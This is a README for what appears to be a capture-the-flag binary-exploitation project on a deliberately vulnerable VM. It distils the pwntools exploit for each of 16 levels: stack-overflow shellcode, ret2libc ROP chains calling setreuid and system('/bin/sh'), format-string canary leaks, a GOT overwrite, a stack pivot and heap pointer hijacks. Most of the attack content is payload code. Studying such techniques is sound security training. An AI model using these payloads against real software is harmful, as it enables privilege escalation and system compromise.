# RainFall

Binary exploitation on a deliberately vulnerable x86-64 VM. Each level is a SUID
binary owned by `flagNN`; exploiting it lets you read `/home/flagNN/.pass`, which
is the SSH password for the next level. 11 mandatory levels (`level00`–`level10`,
the last a boss fight) plus 5 bonus levels (`bonus01`–`bonus05`).

This README is the map. Every exploit is a single, short `exploit.py` written with
**pwntools**: it opens an SSH session to the VM, launches the target, sends the
payload, and prints the flag. This document distills the **core idea** of each
level into a few lines and points you at the full per-level writeup.

- [Repository layout](#repository-layout)
- [How to run](#how-to-run)
- [Anatomy of an `exploit.py`](#anatomy-of-an-exploitpy) — the shape every file shares
- [Addresses and constraints](#addresses-and-constraints) — hard-coded libc, the two payload rules
- [Delivery pattern](#delivery-pattern) — how every level is driven (pwntools + SSH)
- [Level-by-level core](#level-by-level-core) — the distilled exploit for each level
- [Summary table](#summary-table)

---

## Repository layout

```
rainfall/
├── README.md                 ← you are here
├── run_all.sh                ← solve every level in order, print all flags
├── passwords.txt             ← levelNN -> SSH password (seeds run_all.sh)
├── level00/
│   ├── level00.md            ← full writeup: protections, bug, offset, Q&A
│   ├── flag                  ← the 32-char flag recovered for this level
│   └── resources/
│       ├── exploit.py        ← the exploit: a short pwntools + SSH script
│       └── run.sh            ← runs exploit.py locally (`python3 exploit.py`)
├── level01/ … level10/       ← same structure
└── bonus01/ … bonus05/       ← same structure
```

> The exploits run **on your host** (which needs pwntools) and each one **connects
> to the VM over SSH itself** — the `host`/`user`/`password` are set inside
> `exploit.py`, so no password is passed in from outside. The target binaries live
> at `/home/levelNN/<name>` on the VM and are never copied into this repo (the
> subject forbids committing binaries). `run.sh` just runs the local `exploit.py`.

---

## How to run

The VM listens for SSH on port `4242`, reachable as `localhost:4242` through the
VirtualBox NAT forward. **Install pwntools on your host first** (a venv is simplest):

```bash
python3 -m venv ./venv && source venv/bin/activate && pip install pwntools
```

Each `exploit.py` already contains the SSH credentials it needs (`localhost`,
`levelNN`, and that level's password — which is the previous level's flag), so you
do not pass anything in.

### One level

```bash
./levelNN/resources/run.sh
```

`run.sh` simply execs `python3 exploit.py` in that folder; the script SSHes to the
VM, runs the target, and prints the level's `.pass` (the next level's flag) to
stdout. (`run.sh` still accepts `[host] [port]` and `$SSHPASS` for compatibility
with `run_all.sh`, but ignores them — the real values live in `exploit.py`.) You
can equally run `python3 levelNN/resources/exploit.py` directly.

### Every level at once

```bash
./run_all.sh
```

`run_all.sh` runs `level00 → level10 → bonus01 → bonus05`. Each exploit is
**self-sufficient and independent** — there is no password chaining, so one
level failing no longer cascades. For each level it runs `run.sh`, greps a
32-char flag from stdout, and **compares it against the committed `levelNN/flag`
file** (`OK` / `MISMATCH` / `FAIL`). Flaky canary levels (a leaked canary with a
`0x0a` byte truncates `gets`) are retried:

```bash
RETRIES=6 TIMEOUT=60 GAP=2 ./run_all.sh     # these are the defaults
```

Dependencies: **pwntools on your host**. On the VM, the ret2libc levels use `nm`
(binutils); `level04` additionally runs `gcc` there to compile its PATH helper.
No Python is needed on the VM — the exploits run on your host.

---

## Anatomy of an `exploit.py`

pwntools keeps each file short, so there are no section banners — every script
reads top to bottom in the same five beats:

1. **Header comment + constants** — one paragraph explaining the bug and the plan,
   then the level-specific values: the offset, the hard-coded gadget/symbol
   addresses, the UID, the payload layout.
2. **Connect & launch** — `shell = ssh(host='localhost', user='levelNN', …)` then
   `io = shell.process(['/home/levelNN/<bin>'], env={})`.
3. **Leak stage** *(canary levels only)* — `recvuntil` a prompt, `sendline` a
   format string, parse the canary out of the reply.
4. **The core payload** — the one part that differs per level: the overflow bytes,
   the ROP chain, or the shellcode. This is what the [level-by-level](#level-by-level-core)
   section distills.
5. **Drive the shell** — tell the spawned `/bin/sh` to `cat` the flag, then read
   and print it.

The level-specific constants and the core payload (beats 1 and 4) are what you
actually study per level; beats 2, 3 and 5 are the same everywhere and are
described once in [Delivery pattern](#delivery-pattern). To read a level, open its
(short) `exploit.py` alongside its `levelNN.md`.

---

## Addresses and constraints

The whole chain runs with **ASLR off** (`/proc/sys/kernel/randomize_va_space` = 0),
so every address is fixed from run to run. They were resolved once and are now
**hard-coded** at the top of each file, for the VM's **glibc 2.39** at base
`0x7ffff7c00000`:

```python
RDI_GADGET = 0x7ffff7d0f84b   # pop rdi ; ret
RSI_GADGET = 0x7ffff7d10b3d   # pop rsi ; ret
SETREUID   = 0x7ffff7d27330
SYSTEM     = 0x7ffff7c58750
BIN_SH     = 0x7ffff7dcc42f   # "/bin/sh"
```

The non-PIE binaries' own addresses (GOT slots, `relay_buf`, a `leave;ret` gadget)
are read straight from the ELF — `level08` does this with pwntools:

```python
binf = ELF('/tmp/maelcum8', checksec=False)
RELAY_BUF = binf.symbols['relay_buf']
LEAVE_RET = next(binf.search(b'\xc9\xc3'))     # leave ; ret
```

A couple of levels resolve one thing at runtime from the VM itself rather than
hard-coding it: **level04** looks up `execvp`'s offset with `nm -D` run over SSH
(then adds the libc base), and **level07** picks its gadgets from an *executable*
libc segment (a whole-file byte search would return a non-executable copy first).

Two constraints shape every payload:

- **`0x0a`-free.** `gets()`/`fgets()` stop at a newline, so no payload byte may be
  `0x0a`. Gadgets/addresses are chosen to avoid it; if a *leaked canary* happens to
  contain `0x0a`, `gets` truncates the payload and that single run just fails —
  `run_all.sh` retries it.
- **16-byte stack alignment.** `system()` runs a `movaps` that faults (a CPU #GP →
  SIGSEGV) unless `RSP % 16 == 0`. ROP enters via `ret`, which shifts the parity, so
  alignment is a one-bit knob: adding one `ret` gadget flips it. These frames are
  already aligned, so the files keep **0** alignment `ret`s — the line is present
  but commented, to add only if `system` segfaults (only `level07` needs one):

  ```python
  # rop += p64(RET_GADGET)   # alignment: add this line if system segfaults
  ```

---

## Delivery pattern

pwntools drives every level the same way: open an SSH session, launch the target
with `shell.process`, and talk to it with `recvuntil`/`sendline`. Stripped to its
essence (a canary level):

```python
import re
from pwn import *

shell = ssh(host='localhost', user='levelNN', port=4242, password='<prev flag>')
io = shell.process(['/home/levelNN/<bin>'], env={})   # env={} pins the stack layout

# stage 1 (canary levels) — leak in the SAME process; the canary is per-process
io.recvuntil(b'<prompt>')
io.sendline(b'%15$p')
canary = int(re.search(rb'0x[0-9a-fA-F]+', io.recvline()).group(), 16)

# stage 2 — the overflow (restore the canary, then the ROP chain)
io.recvuntil(b'<prompt>')
io.sendline(b'A'*PAD + p64(canary) + b'B'*8 + rop)

# stage 3 — a shell now runs as flagNN; tell it to print the flag
io.sendline(b'cat /home/flagNN/.pass; exit')
print(io.recvall(timeout=3).decode(errors='replace'))
io.close()
```

The details that matter:

- **`env={}`.** Emptying the environment pins the stack layout, so a measured
  address (`level02`) or a fixed `RET_ADDR` (`level00`) stays valid.
- **One process for leak + overflow.** The stack canary is random **per process**,
  so the leak and the overflow that reuses it must happen in the same
  `shell.process` — `recvuntil` on the prompts keeps the two stages in sync.
- **Driving the shell.** Non-interactive levels send `cat …; exit` once the shell
  is up; a few first `sleep(0.5)` so the vulnerable `read()`/`gets()` does not
  swallow the command before `/bin/sh` starts.
- **`recvall` vs `recvrepeat`.** The flaky canary levels (`bonus03`, `bonus05`) end
  with `recvrepeat(2)` + `io.close()` instead of `recvall`: a `0x0a` canary run
  spawns no shell and keeps printing its prompt, which would make `recvall` (reads
  until EOF) hang — `recvrepeat(2)` caps the read at 2s so a bad run fails fast.

Everything below is just a different **core payload** plugged into this pattern.

---

## Level-by-level core

Each entry is the distilled exploit — exactly what changes between levels. `pNN`
means pack as little-endian 64-bit; `canary`/`binsh`/`setreuid`/`system` come from
the resolution step above. Full reasoning (protections, offsets, disassembly) is
in each level's own `levelNN.md`.

### level00 — `case` · stack overflow + shellcode ([writeup](level00/level00.md))

`gets()` with no bounds check, NX off, ASLR off. Drop shellcode on the stack and
return into a NOP sled in front of it.

```python
SC = b"\xeb\x15\x5f..."                        # execve("/bin/cat", "/home/flag00/.pass")
RET_ADDR = 0x7fffffffef00                      # fixed stack addr in the sled (ASLR off)
payload = b"\x90"*88 + p64(RET_ADDR) + b"\x90"*0x200 + SC   # pad(88) + RIP + sled + SC
# cat keeps euid=flag00, so no setreuid and no shell-input needed.
```

### level01 — `ono` · ret2win ([writeup](level01/level01.md))

A hidden function does the privilege work for us; just return into it.

```python
payload = b"A"*72 + p64(0x401292)    # offset 72 -> maintenance_exec(): setreuid + /bin/sh
```

### level02 — `dixie` · shellcode in `argv[0]` ([writeup](level02/level02.md))

The stack is non-executable-free here; smuggle the shellcode in as `argv[0]`, which
lands at a known stack address, and return to it.

```python
SC = b"..."                           # execve("/bin//sh", "-p")  (-p keeps euid=flag02)
overflow = p64(SC_ADDR)*8 + b"\x78"   # overwrite saved rbp/ret with SC_ADDR
io = shell.process([SC], executable="/home/level02/dixie", env={})   # argv[0] IS the shellcode
```

### level03 — `armitage` · ret2libc ([writeup](level03/level03.md))

```python
chain = (p64(POP_RDI)+p64(1020) + p64(POP_RSI)+p64(1020) + p64(setreuid) +
         p64(POP_RDI)+p64(binsh) + p64(system))
payload = b"JOB:" + b"A"*(136-4) + chain      # "JOB:" satisfies validate_job; offset 136
```

### level04 — `riviera` · format string → GOT overwrite ([writeup](level04/level04.md))

`printf(tag)` is called twice. The first call rewrites `printf@GOT` to point at
`execvp`; the second becomes `execvp(tag)` and runs a helper we planted on `PATH`
whose filename *is* the tag. `execvp`'s address is resolved at runtime (`nm -D` on
the VM's libc + the fixed base), then the helper is compiled on the VM with `gcc`.

```python
# overwrite the low 3 bytes of printf@GOT with &execvp, using positional writes
TAG = b"%1$<b0>c%10$hhn%1$<w-b0>c%11$hn"       # this string is also the helper's filename
msg = p64(0x404010) + p64(0x404011)            # positional args 10/11 -> GOT, GOT+1
```

### level05 — `wintermute` · ret2libc ([writeup](level05/level05.md))

```python
chain = (p64(POP_RDI)+p64(1022) + p64(POP_RSI)+p64(1022) + p64(setreuid) +
         p64(POP_RDI)+p64(binsh) + p64(system))
payload = b"A"*120 + chain                     # offset 120
```

### level06 — `3jane` · format-string canary leak + ret2libc ([writeup](level06/level06.md))

First canary leak of the chain — leak and overflow share one process.

```python
send(b"%15$p") -> canary
payload = b"A"*136 + p64(canary) + b"B"*8 + chain   # chain = setreuid(1023)+system
```

### level07 — `sprawl` · canary leak + `fread`-length overflow ([writeup](level07/level07.md))

The length field for a `fread` is attacker-controlled; set it huge to overflow.

```python
send(b"%23$p") -> canary
send(b"deadbeef %04x 0000" % 0x100)            # fread count = 0x100 (bypasses the size check)
payload = (b"A"*72 + p64(canary) + b"B"*8 + rop).ljust(0x100, b"C")
# rop = RET*lead + setreuid(1024) + RET*inner + system   (movaps alignment)
```

### level08 — `maelcum` · canary leak + stack pivot ([writeup](level08/level08.md))

The vulnerable stack is a tiny `.bss` buffer, so pivot `RSP` onto the global
`relay_buf` where the real chain was placed, and finish with an `execve`-family
call (the small stack can't host `system()`).

```python
send(b"%14$p ... %21$p") -> canary        # pick the canary-shaped value from the dump
first  = b"RELAY:<len>".ljust(40,b"A") + p64(canary) + p64(relay_buf) + p64(leave_ret)
second = p64(0) + rop     # rop = setreuid(1025) + (rbx=0; r12=0; rbp=&buf) + one_gadget
# saved rbp=&relay_buf + `leave;ret` moves RSP into relay_buf; the one_gadget execve's /bin/sh
```

### level09 — `neuromancer` · canary leak + `gets` overflow ([writeup](level09/level09.md))

```python
send(b"%13$p %14$p ... %18$p") -> canary
payload = b"A"*136 + p64(canary) + b"B"*8 + rop     # setreuid(1026)+system, 0x0a-free
```

### level10 — `tessier` · **boss** · canary leak + `gets` overflow ([writeup](level10/level10.md))

Same shape as level09, but the leak format string must fit `fgets(0x20)` (31 bytes).

```python
send(b"%9$p %10$p ... %13$p") -> canary          # must fit 31 bytes
payload = b"A"*72 + p64(canary) + b"B"*8 + rop     # setreuid(1027)+system
```

### bonus01 — `zion` · heap overflow → function-pointer hijack ([writeup](bonus01/bonus01.md))

tcache feng-shui puts a data block right before a metadata block; overflow into its
`on_free` function pointer.

```python
payload = b"A"*0x48 + p64(0x31) + b"/bin/sh\x00" + b"B"*0x10 + p64(system)
# overruns meta1->on_free (off 0x68); free_block(1) -> system("/bin/sh"). main() already setreuid'd.
```

### bonus02 — `flatline` · use-after-free + overflow → hijack ([writeup](bonus02/bonus02.md))

```python
payload = b"/bin/sh\x00".ljust(0x40, b"A") + p64(system)
# update(0)'s read overruns execute@+0x68; run(0) -> system("/bin/sh")
```

### bonus03 — `sendai` · command protocol + fmt leak + `gets` ROP ([writeup](bonus03/bonus03.md))

```python
"CONNECT:0" ; "SEND:0" + b"%28$p..%41$p"  -> canary (field %33$p)
"SEND:0"    + b"A"*136 + p64(canary) + b"B"*8 + rop      # setreuid(1030)+system
"QUIT"      # returns into the chain
```

### bonus04 — `matrix` · textbook `gets` ret2libc (no canary, no PIE) ([writeup](bonus04/bonus04.md))

```python
payload = b"A"*0x78 + rop     # setreuid(1031)+system; first 4 bytes != a command -> returns into rop
```

### bonus05 — `environ` · fmt leak + `gets` ROP · final ([writeup](bonus05/bonus05.md))

Two bugs in two functions, joined by the per-process canary.

```python
send(b"%13$p.%14$p.%15$p.%16$p.%17$p") -> canary (field %15$p)
payload = b"A"*0x58 + p64(canary) + b"B"*8 + rop        # setreuid(1032)+system
```

---

## Summary table

| Level | Binary | Technique | Bug | Offset | Canary | NX | PIE |
| --- | --- | --- | --- | --- | :-: | :-: | :-: |
| 00 | `case` | shellcode on stack | `gets` BOF | 88 | – | – | – |
| 01 | `ono` | ret2win | `gets` BOF | 72 | – | ✔ | – |
| 02 | `dixie` | shellcode in `argv[0]` | `gets` BOF | spray¹ | – | – | – |
| 03 | `armitage` | ret2libc | `gets` BOF | 136 | – | ✔ | – |
| 04 | `riviera` | format string → GOT=`execvp` | `printf(tag)` | – | – | ✔ | – |
| 05 | `wintermute` | ret2libc | `gets` BOF | 120 | – | ✔ | – |
| 06 | `3jane` | canary leak + ret2libc | fmt leak + `gets` BOF | 136 | ✔ | ✔ | – |
| 07 | `sprawl` | canary leak + `fread` BOF | fmt leak + `fread` len | 72 | ✔ | ✔ | – |
| 08 | `maelcum` | canary leak + stack pivot | fmt leak + `read` BOF | 40 | ✔ | ✔ | – |
| 09 | `neuromancer` | canary leak + ret2libc | fmt leak + `gets` BOF | 136 | ✔ | ✔ | – |
| 10 | `tessier` | **boss** · canary leak + ret2libc | fmt leak + `gets` BOF | 72 | ✔ | ✔ | – |
| b01 | `zion` | heap overflow → fptr hijack | heap BOF | – | ✔² | ✔ | ✔ |
| b02 | `flatline` | UAF + overflow → fptr hijack | UAF + heap BOF | – | ✔² | ✔ | ✔ |
| b03 | `sendai` | protocol + fmt leak + ROP | fmt leak + `gets` BOF | 136 | ✔ | ✔ | ✔ |
| b04 | `matrix` | ret2libc (no canary) | `gets` BOF | 0x78 | – | ✔ | – |
| b05 | `environ` | fmt leak + ROP · final | fmt leak + `gets` BOF | 0x58 | ✔ | ✔ | ✔ |

> ¹ level02 sprays `SC_ADDR` 8× over the saved-rbp/return region instead of using a
> single exact offset, so the return slot is hit without measuring it.
>
> ² bonus01/bonus02 do have a stack canary, but the stack is never smashed (the bug is
> on the heap), so it is irrelevant.
>
> **ASLR is off and CET is unenforced on every one of the 16 levels** — ASLR via the
> VM's `randomize_va_space=0`, and CET because the CPU lacks SHSTK/IBT even on the
> binaries that advertise it. That is exactly what lets `ret`/ROP run and keeps every
> address fixed from run to run, so the hard-coded libc addresses stay valid — neither
> protection earns a column.
>
> **NX** is off only on level00 and level02 (executable stack → stack shellcode);
> everywhere else it is on and defeated by code reuse / ret2libc.
>
> **RELRO** is only called out where it changes the attack: level04 is **Partial**
> (writable GOT — the format-string target), while bonus01–bonus03 are **Full RELRO**
> (read-only GOT), which is why those hijack a heap function pointer or use stack ROP
> instead of overwriting the GOT.
